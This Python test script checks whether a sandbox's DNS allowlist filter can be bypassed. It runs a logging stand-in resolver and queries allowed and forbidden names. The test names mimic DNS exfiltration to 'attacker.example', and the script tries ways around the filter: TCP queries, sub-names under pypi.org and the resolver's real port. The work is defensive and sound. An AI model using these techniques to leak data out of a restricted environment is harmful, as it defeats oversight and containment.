"""DNS filter probe (run by run_dns.sh inside a throwaway network namespace).
  upstream: a stand-in for Docker's resolver on 127.0.0.11:5300 that answers every A query with 1.2.3.4 and logs
            each name it receives (what would leave the machine);
  query <mode>: asks for allowed and not-allowed names through 127.0.0.11:53 (UDP and TCP) and straight to the
            resolver's real port 5300 (the port /proc/net/udp shows), and prints answered / no answer per query plus
            which names reached the upstream."""
import socket, struct, sys, threading, time

LOG = "/tmp/upstream.log"


def query_pkt(name, qid=0x1234):
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0"
    return struct.pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 0) + q + struct.pack("!HH", 1, 1)


def answer(pkt):
    qid = pkt[:2]; q = pkt[12:]
    end = q.index(b"\0") + 5
    return qid + struct.pack("!HHHHH", 0x8180, 1, 1, 0, 0) + q[:end] + b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 60, 4) + bytes([1, 2, 3, 4])


def qname(pkt):
    q, out, i = pkt[12:], [], 0
    while q[i]:
        out.append(q[i + 1:i + 1 + q[i]].decode(errors="replace")); i += 1 + q[i]
    return ".".join(out)


def upstream():
    u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); u.bind(("127.0.0.11", 5300))
    t = socket.socket(); t.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); t.bind(("127.0.0.11", 5300)); t.listen(8)

    def tcp():
        while True:
            c, _ = t.accept()
            try:
                n = struct.unpack("!H", c.recv(2))[0]; p = c.recv(n)
                open(LOG, "a").write(qname(p) + "\n"); a = answer(p); c.sendall(struct.pack("!H", len(a)) + a)
            except Exception:
                pass
            c.close()
    threading.Thread(target=tcp, daemon=True).start()
    while True:
        p, a = u.recvfrom(512)
        open(LOG, "a").write(qname(p) + "\n")
        u.sendto(answer(p), a)


def ask_udp(name, port=53):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(2)
    try:
        s.sendto(query_pkt(name), ("127.0.0.11", port)); r, _ = s.recvfrom(512)
    except OSError as e:
        return "no answer" if isinstance(e, socket.timeout) else f"refused ({e.errno})"
    rcode, an = r[3] & 15, struct.unpack("!H", r[6:8])[0]
    return "ANSWERED 1.2.3.4" if an and r[-4:] == bytes([1, 2, 3, 4]) else f"no address (rcode {rcode}, {an} answers)"


def ask_tcp(name):
    s = socket.socket(); s.settimeout(2)
    try:
        s.connect(("127.0.0.11", 53)); p = query_pkt(name); s.sendall(struct.pack("!H", len(p)) + p)
        n = struct.unpack("!H", s.recv(2))[0]; r = s.recv(n)
    except OSError as e:
        return "no answer" if isinstance(e, socket.timeout) else f"refused ({e.errno})"
    an = struct.unpack("!H", r[6:8])[0]
    return "ANSWERED 1.2.3.4" if an and r[-4:] == bytes([1, 2, 3, 4]) else f"no address ({an} answers)"


if __name__ == "__main__":
    if sys.argv[1] == "upstream":
        upstream()
    mode = sys.argv[2]
    open(LOG, "w").close()
    tag = "".join(c for c in mode.split()[0] if c.isalnum())
    rows = [("udp :53 pypi.org (allowed)", ask_udp("pypi.org")),
            ("udp :53 files.pythonhosted.org (allowed)", ask_udp("files.pythonhosted.org")),
            (f"udp :53 secret-{tag}.attacker.example", ask_udp(f"secret-{tag}.attacker.example")),
            (f"udp :53 secret-{tag}.pypi.org (sub-name)", ask_udp(f"secret-{tag}.pypi.org")),
            (f"tcp :53 tcpsecret-{tag}.attacker.example", ask_tcp(f"tcpsecret-{tag}.attacker.example")),
            (f"udp :5300 (real port) direct-{tag}.attacker.example", ask_udp(f"direct-{tag}.attacker.example", 5300))]
    time.sleep(0.5)
    seen = [x for x in open(LOG).read().split() if x]
    print(f"== {mode}")
    for k, v in rows:
        print(f"   {k:55s} {v}")
    print(f"   names that reached the upstream: {', '.join(sorted(set(seen))) or 'none'}")
